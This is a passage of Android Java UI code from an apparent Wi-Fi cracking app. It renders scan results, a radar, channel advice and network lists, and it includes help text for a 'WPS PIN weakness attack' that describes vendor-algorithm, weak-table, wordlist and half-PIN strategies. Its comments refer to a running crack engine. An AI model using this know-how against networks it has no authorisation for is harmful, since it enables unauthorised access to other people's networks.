            + "   · 未验证：观察到相关迹象，但缺少足够证据证明结果。\n"
            + "   · 失败：明确被拒或超时等否定结果。\n"
            + "   · 成功：需要协议层终局证据；本工具通常只能到“已观察到迹象”这一档，"
            + "不会把普通响应当成成功。\n\n"
            + "8. AP 可能有锁定与限流\n"
            + "   连续失败尝试可能让路由器进入 WPS 锁定或限流状态，需要等待或重启路由器。\n\n"
            + "9. 为什么不能把超时、关联状态当成成功证据\n"
            + "   关联成功、出现新网络配置、命令返回成功，都可能来自其它原因（例如手机连回了别的网）。"
            + "它们各自只能证明“发生过某件事”，不能证明“这条 PIN 是对的”。\n\n"
            + "10. 使用范围\n"
            + "    仅在你本人拥有、或已获得明确书面授权的网络上使用。"
            + "对他人网络进行尝试可能违法。\n"
            : "1. What is WPS PIN\n"
            + "   WPS is a convenience pairing feature; one mode uses an 8-digit PIN.\n\n"
            + "2. Where the weakness is\n"
            + "   The 8th digit is a checksum, and some vendors derive defaults from "
            + "predictable data (MAC/model). So the full space need not be exhausted.\n\n"
            + "3. The four strategies\n"
            + "   Vendor algorithms / built-in weak PIN table / your imported list / half-PIN split.\n\n"
            + "4. Limits\n"
            + "   Vendor rules only apply to known models; weak tables cover old gear; "
            + "your list depends on your data; half-PIN is slow and may trip rate limits. "
            + "None guarantees success.\n\n"
            + "5. Seeing WPS does not mean it can be verified\n"
            + "   Broadcasting WPS info is not the same as accepting external PIN input.\n\n"
            + "6. Local root/channel OK does not mean the AP supports it\n"
            + "   It only means your device can run the attempt.\n\n"
            + "7. Unknown / unverified / failed / success\n"
            + "   Unknown = no evidence yet; unverified = signs only; failed = denied; "
            + "success requires protocol-terminal evidence, which this tool usually cannot obtain.\n\n"
            + "8. APs may lock out or rate-limit\n\n"
            + "9. Why timeouts / association are not proof\n"
            + "   They can come from other causes and do not prove the PIN is correct.\n\n"
            + "10. Scope\n"
            + "    Use only on networks you own or are explicitly authorised to test.\n";

        try {
            io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this,
                    L.s("WPS PIN 弱点攻击 · 说明", "WPS PIN weakness attack · help"), body);
        } catch (Throwable t) {
            // 极端情况下退回最简提示，绝不无声失败
            android.widget.Toast.makeText(this,
                    L.s("帮助打开失败：" + t, "help failed: " + t), android.widget.Toast.LENGTH_LONG).show();
        }
    }

    /** 分区标题：左侧小琥珀竖条 + 上锁字距的标签。竖条是全应用统一的视觉锚点，
     *  让每个分区的标题一眼能定位，比纯文字更有设计感。 */
    private LinearLayout sectionLabel(String s) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(px(4), px(20), 0, px(10));
        View bar = new View(this);
        bar.setBackground(roundBg(ACCENT, 2f));
        bar.setLayoutParams(new LinearLayout.LayoutParams(px(3), px(13)));
        row.addView(bar);
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextSize(AmberTheme.FS_LABEL);
        t.setTextColor(ACCENT);
        t.setLetterSpacing(0.16f);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setIncludeFontPadding(false);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.leftMargin = px(8);
        row.addView(t, lp);
        return row;
    }

    private final Scanner.Listener scanListener = new Scanner.Listener() {
        @Override
        public void onResults(List<NetRecord> records) {
            lastRecords = records;
            // 与上一次比对：刷新这件事才有信息量（新增/消失了几台）
            java.util.List<String> now = new java.util.ArrayList<>();
            for (NetRecord r : records) now.add(r.bssid);
            lastDiff = io.github.wlmosv_png.wpaforge.scan.ScanDiff.of(lastBssids, now);
            lastBssids = now;
            if (currentTab == 0) {
                renderRecords(records);
                updateRadarStatus();
            }
        }

        /**
         * 扫描器报上来的**原因**（只记录，不直接画到屏幕上）。
         *
         * <h3>为什么改成只记录（2026-11-02 用户截图）</h3>
         * 原来这里直接写文案 + 显示。而破解过程中引擎会不停断开／重连 WiFi，
         * 扫描结果时有时无 —— 于是这条提示**一闪一闪**地出现，
         * 用户看到的就是「破解时一下下显示 WiFi 未连接」。
         *
         * <p>更糟的是没人清它：WiFi 恢复、38 个热点就在雷达上转，
         * 红字还挂在下面（观测页那条「WiFi 未开启」就是上一轮留下的）。
         *
         * <p>现在统一由 {@link #refreshObserveNotice} 在每次渲染时**按真实状态**
         * 重新决定显示什么 —— 状态好了就消失，不需要谁来"记得清"。
         */
        @Override
        public void onNotice(String message, boolean isError) {
            lastScanNotice = message;
            lastScanNoticeIsError = isError;
            ui.post(() -> refreshObserveNotice(lastRecords));
        }
    };

    /**
     * 观测页提示条的**唯一决策点**。
     *
     * <h3>它替掉了三个各写各的写入点</h3>
     * 旧实现有三处直接写 observeNotice（Scanner 的 onNotice、renderRecords 里
     * 「暂时扫不到网络」、切页时清），互相不知道对方写过什么 —— 于是出现
     * 「WiFi 明明开着、38 个热点在雷达上，下面还挂着『WiFi 未开启』」，
     * 以及「破解时提示一闪一闪」。现在只有一个地方决定显示什么，
     * 而且**每次都按真实状态重算**，不需要谁来记得清除。
     *
     * <h3>优先级（自高到低）</h3>
     * <ol>
     *   <li><b>需要用户行动</b>（权限缺失 / 定位关闭 / WiFi 开关关闭）→ 红字。
     *       这三条都是「不处理就永远扫不到」，必须显眼。</li>
     *   <li><b>破解运行中</b> → 直接隐藏。引擎正在反复断开／重连 WiFi，
     *       这段时间扫不到网是**预期行为**，报警只会制造假故障。</li>
     *   <li><b>已有结果</b> → 隐藏（能扫到就说明前面的问题都过去了）。</li>
     *   <li><b>暂无结果</b> → 弱色一行说明原因（灰字，不用红）。</li>
     * </ol>
     */
    private void refreshObserveNotice(List<io.github.wlmosv_png.wpaforge.core.NetRecord> records) {
        if (observeNotice == null) return;

        String blocker = observeBlocker();
        if (blocker != null) {
            if (!blocker.contentEquals(observeNotice.getText())) observeNotice.setText(blocker);
            observeNotice.setTextColor(DANGER);
            if (observeNotice.getVisibility() != View.VISIBLE) {
                observeNotice.setVisibility(View.VISIBLE);
            }
            return;
        }

        // 破解中：不报「扫不到」——那是引擎在切网，不是故障
        if (io.github.wlmosv_png.wpaforge.CrackService.isRunning()) {
            observeNotice.setVisibility(View.GONE);
            return;
        }

        boolean hasRecords = records != null && !records.isEmpty();
        if (hasRecords) {
            observeNotice.setVisibility(View.GONE);
            return;
        }

        // 暂无结果：给一行弱提示，说清是「还在扫」还是「系统限流」
        String soft = (scanner != null && !scanner.lastScanAccepted())
                ? L.s("暂时扫不到网络 · ", "No networks yet · ") + scanner.scanGateLabel()
                : L.s("正在扫描…", "Scanning…");
        if (!soft.contentEquals(observeNotice.getText())) observeNotice.setText(soft);
        observeNotice.setTextColor(TEXT_DIM);
        if (observeNotice.getVisibility() != View.VISIBLE) {
            observeNotice.setVisibility(View.VISIBLE);
        }
    }

    /**
     * 当前**需要用户行动**的阻塞项；没有则返回 {@code null}。
     *
     * <p>关键是「按真实状态判断」而不是「信上一次的报错」—— 用户开了 WiFi，
     * 这里立刻就不再返回它，提示自然消失。
     */
    private String observeBlocker() {
        try {
            android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager)
                    getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm == null) {
                return L.s("此设备无法访问 WiFi 服务", "This device cannot access the Wi-Fi service");
            }
            if (!wm.isWifiEnabled()) {
                return L.s("WiFi 未开启，请先打开 WiFi 开关",
                        "Wi-Fi is off — turn it on first");
            }
        } catch (Throwable ignored) { }

        // 定位开关：Android 10 起关着时系统不返回任何扫描结果
        try {
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.P) {
                android.location.LocationManager lm = (android.location.LocationManager)
                        getSystemService(LOCATION_SERVICE);
                if (lm != null && !lm.isLocationEnabled()) {
                    return L.s("系统定位开关没打开：Android 10 起定位关着时系统不返回任何扫描结果。"
                                    + "请下拉通知栏打开「定位」再试。",
                            "Location is off: since Android 10 the system returns no scan "
                                    + "results while location is off. Turn Location on and retry.");
                }
            }
        } catch (Throwable ignored) { }

        // 定位权限（Android 12+ 需要 NEARBY_WIFI_DEVICES，运行时权限已由设置页申请）
        try {
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION)
                    != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                return L.s("缺少定位权限：没有它系统不会返回扫描结果。",
                        "Missing location permission: without it the system returns "
                                + "no scan results.");
            }
        } catch (Throwable ignored) { }

        return null;
    }

    private void renderRecords(List<NetRecord> records) {
        if (radar == null || signalBoard == null || netList == null) return;

        // 应用筛选
        List<NetRecord> visible = new ArrayList<>();
        for (NetRecord r : records) {
            if (passFilter(r)) visible.add(r);
        }

        // 中心只放两个词：数字大、单位小。以前副文字带「· 最强 -41 dBm」，
        // 横向铺得太宽，会和内环的点/汇聚标撞在一起（截图里正压着）
        // 一个网络都扫不到时，把「为什么没有」说清楚：权限/Wi-Fi 关/系统限流
        // （有结果时不提限流 —— 那是噪音，用户也不该操心系统那 30 秒）
        refreshObserveNotice(records);

        radar.setCenterText(String.valueOf(visible.size()), L.s("个网络", "networks"));

        // 雷达：**一 AP 一点**，半径＝信号档位（越强越靠里），**方位角＝信道**。
        // 圆盘因此是一张频谱图：上半圆 2.4G 的 14 条信道、下半圆 5G 的 4 个 UNII 组，
        // 同一扇区里点越多＝那条信道越挤。信道不变方位就不变，
        // 所以刷新时点不会乱跳（旧的写法把「按信号排序的序号」当角度，一抖就换位）。
        List<NetRecord> byStrong = new ArrayList<>(visible);
        java.util.Collections.sort(byStrong, (a, b) -> b.rssi - a.rssi);
        RadarSweep.Blip[] blips = new RadarSweep.Blip[byStrong.size()];
        for (int i = 0; i < byStrong.size(); i++) {
            NetRecord r = byStrong.get(i);
            blips[i] = new RadarSweep.Blip(r.bssid, r.channel, r.is5Ghz, r.signalLevel(),
                    r.security != NetRecord.Security.OPEN
                            && r.security != NetRecord.Security.WEP);
        }
        radar.setBlips(blips);
        renderRadarStats(visible);
        renderSignalBoard(visible);

        netList.removeAllViews();
        /*
         * 列表按 SSID 聚合展示。
         *
         * Scanner 现在返回全量 AP（同一 SSID 可能有多个 BSSID），
         * 这里把同 SSID 的合成一组，组头带 AP 个数，组内按信号降序。
         * 单 AP 场景退化成原来的平铺样子，不多一个字。
         */
        List<SsidGroup.Group> groups = SsidGroup.group(visible);
        for (SsidGroup.Group g : groups) {
            netList.addView(groupHeader(g));
            for (NetRecord r : g.members) {
                netList.addView(netRow(r));
            }
        }
        if (visible.isEmpty()) {
            LinearLayout empty = AmberTheme.emptyBox(this, dp,
                    netFilter == FILTER_ALL
                            ? emptyTextWithDiag()
                            : L.s("当前筛选下没有匹配的网络。", "No networks match the current filter."),
                    netFilter == FILTER_ALL
                            ? L.s("点上面的「全部」可清除筛选", "Tap “All” above to clear the filter")
                            : L.s("换个筛选看看", "Try another filter"));
            netList.addView(empty);
        }

        // 信道占用图：横向条比纯文字更直观，直接替换掉原来的文字建议
        ChannelAnalyzer.Report rep = ChannelAnalyzer.analyze(records);
        if (channelBars != null) channelBars.setReport(rep);
        renderChannelAdvice(rep);
    }

    /**
     * 信道建议卡。
     *
     * ChannelAnalyzer 早就算出 recommended24 / recommended5，但结果只喂给了
     * ChannelBars 画图 —— 图上那条绿色高亮没有任何文字说明，用户得自己悟
     * "绿的是最空的"。这里把结论直白讲出来：换哪条、当前那条有多挤。
     *
     * 某频段一个 AP 都没有时不显示对应行，不用"无数据"占位。
     */
    private void renderChannelAdvice(ChannelAnalyzer.Report rep) {
        if (adviceCard == null || adviceBoxRef == null) return;
        if (rep == null) {
            adviceBoxRef.setVisibility(View.GONE);
            return;
        }

        StringBuilder sb = new StringBuilder();

        int shown = 0;
        if (rep.recommended24 > 0) {
            sb.append(L.s("2.4G 建议 ", "2.4G -> "))
              .append("ch").append(rep.recommended24)
              .append("  ").append(loadHint(rep.stats24, rep.recommended24))
              .append('\n');
            shown++;
        }
        if (rep.recommended5 > 0) {
            sb.append(L.s("5G 建议 ", "5G -> "))
              .append("ch").append(rep.recommended5)
              .append("  ").append(loadHint(rep.stats5, rep.recommended5))
              .append('\n');
            shown++;
        }

        if (shown == 0) {
            adviceBoxRef.setVisibility(View.GONE);
            return;
        }

        sb.append(L.s("(改路由器信道后重扫，占用会变)",
                "(Rescan after changing your router channel)"));

        adviceCard.setText(sb.toString().trim());
        adviceBoxRef.setVisibility(View.VISIBLE);
    }

    /** 某信道的拥挤度描述 */
    private String loadHint(List<ChannelAnalyzer.ChannelStat> stats, int channel) {
        if (stats == null) return "";
        for (ChannelAnalyzer.ChannelStat st : stats) {
            if (st.channel == channel) {
                if (st.apCount <= 0) return L.s("无占用", "empty");
                return L.f("%d 个 AP", "%d APs", st.apCount);
            }
        }
        return "";
    }

    /**
     * SSID 组头。只有一个 AP 时返回零高度空 View（退化成原平铺列表）；
     * 多 AP 时显示 "名称 · N 个 AP · 跨 M 个信道 · 信号差 X dB"。
     */
    /**
     * SSID 组头。只有一个 AP 时返回零高度空 View（退化成原平铺列表）；
     * 多 AP 时显示 "名称 · N 个 AP · 跨 M 个信道 · 信号差 X dB"。
     *
     * <p>改版后上方加一条极淡分隔线：同 SSID 的多 AP 与前后条目分开，
     * 长列表里更容易看出"这一组到哪儿结束"。
     */
    private View groupHeader(SsidGroup.Group g) {
        if (!g.isMesh()) return new TextView(this);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams bp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bp.topMargin = px(12);
        bp.bottomMargin = px(6);
        box.setLayoutParams(bp);

        box.addView(AmberTheme.divider(this, dp));

        TextView t = new TextView(this);
        StringBuilder sb = new StringBuilder(g.ssid);
        sb.append("  ").append(L.f("%d 个 AP", "%d APs", g.size()));
        if (g.distinctChannels() > 1) {
            sb.append(" · ").append(L.f("跨 %d 个信道", "%d channels", g.distinctChannels()));
        }
        int spread = g.best.rssi - g.worstRssi();
        if (spread >= 10) {
            sb.append(" · ").append(L.f("信号差 %d dB", "delta %d dB", spread));
        }
        t.setText(sb.toString());
        t.setTextSize(AmberTheme.FS_BODY);
        t.setTextColor(ACCENT);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setPadding(px(4), px(6), 0, 0);
        box.addView(t);
        return box;
    }

    /**
     * 观测页"没扫到网络"时展示的文案。
     *
     * 不再是干巴巴一句"还没扫描到" —— 而是把 Scanner 记下的真实原因
     * 和特权通道（root）的结果一起摊开，用户一眼能看出
     * 是权限问题、WiFi 没开、还是系统节流。
     */
    private String emptyTextWithDiag() {
        String base = L.s("还没扫描到网络。请确认「定位」开关已打开、WiFi 已开启、权限已授予。",
                "No networks found. Check that Location is on, Wi-Fi is on, and permissions are granted.");
        if (scanner == null) return base;

        StringBuilder sb = new StringBuilder(base);
        String d = scanner.lastDiagnostic();
        if ("LOCATION_OFF".equals(d)) {
            sb.append(L.s("  定位开关没打开 —— 扫描为空最常见的原因，权限给了也没用，请下拉通知栏打开「定位」。",
                    "  Location is off - the most common cause of an empty scan; permissions alone are not enough."));
        }
        if (d != null && !d.isEmpty()) {
            sb.append("\n\n").append(L.s("诊断: ", "Diagnostic: ")).append(d);
        }
        String priv = scanner.privilegedDiagnostic();
        if (priv != null && !priv.isEmpty()) {
            sb.append("\n");
            if ("PRIV_UNAVAILABLE".equals(priv)) {
                sb.append(L.s("系统通道不可用：本机没有可用的 root（判定依赖 su + cmd wifi）。",
                        "System channel unavailable: no working root (verdicts need su + cmd wifi)."));
            } else if ("PRIV_EMPTY".equals(priv)) {
                sb.append(L.s("系统通道可用，但系统本身也没有扫描数据。",
                        "The system channel works, but the system itself has no scan data."));
            } else {
                sb.append(priv);
            }
        }
        return sb.toString();
    }

    /**
     * 信号分布板（替代原来那根单调柱状图）。
     *
     * <h3>为什么换掉柱状图</h3>
     * 原来那根「按信号排序的阶梯」只有形状、没有名字：36 根柱子长得一模一样，
     * 用户看不出哪根是谁 —— 既不构成"分布"的概念，也看不到具体 WiFi。现在给两件事：
     * <ol>
     *   <li><b>五档统计</b>：强/弱各多少台，这才是"分布"；</li>
     *   <li><b>最强 10 台</b>：名字 + 强度条 + dBm，具体是哪个 WiFi 一目了然，
     *       条的颜色与雷达上的点同源（同一个网络两处一个色）。</li>
     * </ol>
     * 其余网络在下方「发现网络」逐行列出，这里不重复堆一遍。
     */
    private void renderSignalBoard(List<NetRecord> visible) {
        if (signalBoard == null) return;
        signalBoard.removeAllViews();
        if (visible == null || visible.isEmpty()) {
            signalBoard.addView(AmberTheme.centeredHint(this,
                    L.s("暂无扫描结果", "No scan results yet")));
            return;
        }

        int[] bands = new int[5];
        for (NetRecord r : visible) {
            bands[Math.max(0, Math.min(4, r.signalLevel()))]++;
        }
        /* 5 个 chip 的文案（2026-12-05，真机虚拟屏第二轮）。
         *
         * 第一轮改成 weight=1 等分后不再竖排，但 5 格 × 59dp 装不下
         * 「Excellent 6」「Very weak 1」—— 截图里变成「Excell…」「Very w…」。
         *
         * 英文侧换成单字档（Weak / Fair / Good / Strong / Best）：
         * 加数字共 7~8 字符，59dp 够用；语义与中文「很弱/偏弱/一般/良好/极强」
         * 一一对应。中文侧完全不变。 */
        String[] names = {L.s("很弱", "Poor"), L.s("偏弱", "Weak"), L.s("一般", "Fair"),
                L.s("良好", "Good"), L.s("极强", "Great")};
        /* 信号分布 5 个 chip（2026-12-05，真机虚拟屏实测修正）。
         *
         * 旧实现 5 个都是 WRAP_CONTENT 横排。中文「很弱 3 / 偏弱 3 / …」总宽 267dp
         * 刚好放下；英文「Very weak 3 / Weak 3 / Fair 3 / Good 3 / Excellent 3」
         * 总宽 319dp > 可用 296dp —— 真机截图里最右侧的「Very weak 3」
         * 被压成一个字宽、竖排显示。
         *
         * 改成每个 chip weight=1 等分 + 单行 + 省略：
         * 任何语言下 5 格都均匀，过长时出现「…」而不是竖条。 */
        LinearLayout bandRow = new LinearLayout(this);
        bandRow.setOrientation(LinearLayout.HORIZONTAL);
        for (int lv = 4; lv >= 0; lv--) {
            TextView chip = new TextView(this);
            chip.setText(names[lv] + " " + bands[lv]);
            chip.setTextSize(AmberTheme.FS_LABEL);
            chip.setTextColor(AmberTheme.signalColor(lv));
            // 内边距 4→2：真机第三轮实测 "Great 7" 仍差几 dp，收到 2 刚好放下
            chip.setPadding(px(2), px(4), px(2), px(4));
            chip.setBackground(roundBg(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
            chip.setGravity(Gravity.CENTER);
            chip.setSingleLine(true);
            chip.setEllipsize(TextUtils.TruncateAt.END);
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            lp.rightMargin = px(4);
            bandRow.addView(chip, lp);
        }
        signalBoard.addView(bandRow);

        List<NetRecord> top = new ArrayList<>(visible);
        java.util.Collections.sort(top, (a, b) -> b.rssi - a.rssi);
        int shown = Math.min(10, top.size());
        for (int i = 0; i < shown; i++) {
            signalBoard.addView(signalBoardRow(top.get(i)));
        }
        if (top.size() > shown) {
            TextView more = new TextView(this);
            more.setText(L.f("共 %d 台 · 其余 %d 台见下方「发现网络」",
                    "%d APs · the other %d are listed under Networks found",
                    top.size(), top.size() - shown));
            more.setTextSize(AmberTheme.FS_LABEL);
            more.setTextColor(AmberTheme.TEXT_FAINT);
            more.setPadding(0, px(9), 0, 0);
            signalBoard.addView(more);
        }
    }

    /** 分布板的一行：名字 + 强度条 + dBm。 */
    private View signalBoardRow(NetRecord r) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rlp.topMargin = px(8);
        row.setLayoutParams(rlp);

        TextView name = new TextView(this);
        name.setText(r.displayName());
        name.setTextSize(AmberTheme.FS_BODY);
        name.setTextColor(TEXT);
        name.setSingleLine(true);
        name.setEllipsize(TextUtils.TruncateAt.END);
        row.addView(name, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1.1f));

        // 条长按**档位**取（与雷达上那道环一一对应），不是连续比例 ——
        // 实测环境里大多数 AP 都在 -40~-60，连续比例会让所有条看起来一样长。
        int level = r.signalLevel();
        FrameLayout track = new FrameLayout(this);
        track.setBackground(roundBg(AmberTheme.SUNKEN, 4f));
        View fill = new View(this);
        fill.setBackground(roundBg(AmberTheme.signalColor(level), 4f));
        track.addView(fill, new FrameLayout.LayoutParams(
                px((int) (10 + 82 * (level + 1) / 5f)), ViewGroup.LayoutParams.MATCH_PARENT));
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(px(94), px(9));
        tlp.leftMargin = px(8);
        tlp.rightMargin = px(8);
        row.addView(track, tlp);

        TextView dbm = new TextView(this);
        dbm.setText(r.rssi + "");
        dbm.setTextSize(AmberTheme.FS_LABEL);
        dbm.setTextColor(AmberTheme.signalColor(r.signalLevel()));
        dbm.setTypeface(Typeface.MONOSPACE);
        dbm.setGravity(Gravity.END);
        row.addView(dbm, new LinearLayout.LayoutParams(px(38),
                ViewGroup.LayoutParams.WRAP_CONTENT));
        return row;
    }

    /**
     * 单个网络一行（卡片样式）。
     *
     * <h3>改了什么</h3>
     * <ul>
     *   <li>左侧多一条 3dp 的**信号色条** —— 列表能竖着扫一眼看强弱；</li>
     *   <li>右侧 dBm 用等宽字体（数字对齐、可比较），等级文字降为辅助；</li>
     *   <li>安全类型改成胶囊：无保护＝红胶囊，已加密＝绿胶囊，扫列表时不再靠读字。</li>
     * </ul>
     * <p>展示的信息与改版前**逐项相同**（BSSID / 信道 / 频段 / 安全 / WPS / 厂商 /
     * 估算距离 / 带宽代际），一个字段都没少。
     */
    /**
     * 单个网络一行（卡片样式）。
     *
     * <h3>第二次修正：内容不许被截断</h3>
     * 第一版把地址与厂商/距离全塞进一行再 ellipsize，结果长 SSID 或长厂商名
     * 会变成 "WP…"（用户截图指出）。现在按信息层级拆开：
     * <ul>
     *   <li><b>名称</b>一行（可以截断 —— 名字本身长，右侧还有固定宽度指标区）；</li>
     *   <li><b>地址行</b>：MAC · 信道 · 频段（等宽，一行放得下）；</li>
     *   <li><b>信息行</b>：带宽代际 · WPS · 厂商 · 估算距离，**允许换行不截断**；</li>
     *   <li>右侧指标区固定宽度（dBm / 等级 / 安全胶囊），所以左边永远不会被挤窄。</li>
     * </ul>
     * 展示字段与最初版本**逐项相同**，只是换了排布方式。
     */
    private View netRow(NetRecord r) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setBackground(roundBgStroked(AmberTheme.CARD, AmberTheme.EDGE, AmberTheme.RADIUS_CARD, 0.8f));
        row.setPadding(px(14), px(13), px(12), px(13));
        LinearLayout.LayoutParams rp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rp.bottomMargin = px(7);
        row.setLayoutParams(rp);

        // 信号色条：等级色，一眼看强弱
        View sigBar = new View(this);
        sigBar.setBackground(roundBgStatic(AmberTheme.signalColor(r.signalLevel()), 2f));
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                px(3), ViewGroup.LayoutParams.MATCH_PARENT);
        slp.rightMargin = px(12);
        row.addView(sigBar, slp);

        // 左列：名称 / 地址 / 其余信息
        LinearLayout left = new LinearLayout(this);
        left.setOrientation(LinearLayout.VERTICAL);

        TextView name = new TextView(this);
        name.setText(r.displayName());
        name.setTextSize(AmberTheme.FS_TITLE);
        name.setTextColor(TEXT);
        name.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        name.setSingleLine(true);
        name.setEllipsize(TextUtils.TruncateAt.END);
        left.addView(name);

        TextView addr = new TextView(this);
        addr.setText(r.bssid + "   ch" + r.channel + (r.is5Ghz ? " · 5G" : " · 2.4G"));
        addr.setTextSize(FS_TINY);
        addr.setTextColor(AmberTheme.TEXT_DIM);
        addr.setTypeface(Typeface.MONOSPACE);
        addr.setSingleLine(true);
        LinearLayout.LayoutParams alp2 = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        alp2.topMargin = px(4);
        left.addView(addr, alp2);

        // 信息行：带宽代际（琥珀）+ 其余（次级色）；**可换行，不截断**
        ScanDetail sd = scanner == null ? ScanDetail.UNKNOWN : scanner.detailOf(r);
        String vendor = io.github.wlmosv_png.wpaforge.scan.OuiLookup.isRandomized(r.bssid)
                ? L.s("随机 MAC", "random MAC")
                : io.github.wlmosv_png.wpaforge.scan.OuiLookup.vendor(this, r.bssid);
        StringBuilder meta = new StringBuilder();
        if (!sd.isEmpty()) meta.append(sd.label());
        if (r.wpsSupported) meta.append(meta.length() > 0 ? "  ·  " : "").append("WPS");
        if (vendor != null && !vendor.isEmpty()) {
            meta.append(meta.length() > 0 ? "  ·  " : "").append(vendor);
        }
        if (!r.isHidden() && r.estimatedDistanceMeters() > 0) {
            meta.append(meta.length() > 0 ? "  ·  " : "")
                    .append("≈").append(r.estimatedDistanceMeters()).append("m");
        }
        if (meta.length() > 0) {
            TextView info = new TextView(this);
            android.text.SpannableString sp =
                    new android.text.SpannableString(meta.toString());
            if (!sd.isEmpty()) {
                sp.setSpan(new android.text.style.ForegroundColorSpan(ACCENT), 0,
                        sd.label().length(), android.text.Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            }
            info.setText(sp);
            info.setTextSize(FS_TINY);
            info.setTextColor(AmberTheme.TEXT_DIM);
            info.setTypeface(Typeface.MONOSPACE);
            info.setSingleLine(false);          // 允许折行 —— 宁可多一行，不可截断
            info.setMaxLines(2);
            LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            mlp.topMargin = px(3);
            left.addView(info, mlp);
        }

        row.addView(left, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // 右列：固定宽度（dBm / 等级 / 安全胶囊）
        LinearLayout right = new LinearLayout(this);
        right.setOrientation(LinearLayout.VERTICAL);
        right.setGravity(Gravity.END);
        right.setMinimumWidth(px(76));

        TextView dbm = new TextView(this);
        dbm.setText(r.rssi + " dBm");
        dbm.setTextSize(AmberTheme.FS_BODY);
        dbm.setTextColor(AmberTheme.signalColor(r.signalLevel()));
        dbm.setTypeface(Typeface.MONOSPACE);
        dbm.setGravity(Gravity.END);
        dbm.setSingleLine(true);
        right.addView(dbm);

        TextView lvl = new TextView(this);
        lvl.setText(levelText(r.signalLevel()));
        lvl.setTextSize(FS_TINY);
        lvl.setTextColor(AmberTheme.TEXT_DIM);
        lvl.setGravity(Gravity.END);
        right.addView(lvl);

        TextView sec = new TextView(this);
        boolean weak = r.security == NetRecord.Security.OPEN
                || r.security == NetRecord.Security.WEP;
        sec.setText(weak ? L.s("无保护", "No protection") : securityLabel(r.security));
        sec.setTextSize(FS_TINY);
        sec.setTextColor(weak ? DANGER : OK_GREEN);
        sec.setGravity(Gravity.CENTER);
        sec.setBackground(roundBg(weak ? AmberTheme.DANGER_SOFT_BG : AmberTheme.OK_BG,
                AmberTheme.RADIUS_CHIP));
        sec.setPadding(px(8), px(3), px(8), px(3));
        LinearLayout.LayoutParams sclp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sclp.topMargin = px(6);
        right.addView(sec, sclp);

        row.addView(right);
        return row;
    }

    /** RSSI → 档位（与 NetRecord.signalLevel 同一把尺子；UI 侧小工具，不动业务类）。 */
    private static int levelOfRssi(int rssi) {
        if (rssi >= -50) return 4;
        if (rssi >= -60) return 3;
        if (rssi >= -70) return 2;
        if (rssi >= -80) return 1;
        return 0;
    }

    private String levelText(int lv) {
        switch (lv) {
            case 4: return L.s("极强", "Excellent");
            case 3: return L.s("良好", "Good");
            case 2: return L.s("一般", "Fair");
            case 1: return L.s("偏弱", "Weak");
            default: return L.s("很弱", "Very weak");
        }
    }

    private String securityLabel(NetRecord.Security s) {
        switch (s) {
            case OPEN: return L.s("开放", "Open");
            case WEP: return L.s("WEP(已过时)", "WEP (deprecated)");
            case WPA: return "WPA";
            case WPA2: return "WPA2";
            case WPA3: return "WPA3(SAE)";
            case WPA2_WPA3: return "WPA2/3(SAE)";
            case OWE: return "OWE";
            default: return L.s("未知", "Unknown");
        }
    }

    // ==================== 观测页「铠甲合体」入场 ====================
    //
    //   B 充能扫描：一条琥珀光带自上而下扫过整页
    //   A 装甲拼合：每块卡从 0.92 缩放 + 2° 倾角 + 偏移「插」到位，
    //              同时四角弹出锁定框、边框亮一下、结束后轻轻一震
    //   C 卡扣锁死：五个页签依次 1.18→1.0 弹进底座，当前页最后扣上
    //
    // 只做可逆的属性动画；四角框/光带/火花全部画在自建的覆盖 View 上。
    // 任何一步出错就地跳过；2.6s 后无条件复位并摘掉覆盖层。

    /** 运行中状态大字的呼吸动画（「持续输出」最直接的那个信号）。 */
    private ObjectAnimator runPulse;

    /**
     * 运行中：让状态大字自己呼吸；非运行：立刻停掉并恢复不透明。
     *
     * <p>为什么放在这个控件上：用户要的是「单独控件的持续输出」，
     * 而「跑没跑」本来就写在状态大字里 —— 让它动起来，不用新增任何控件、
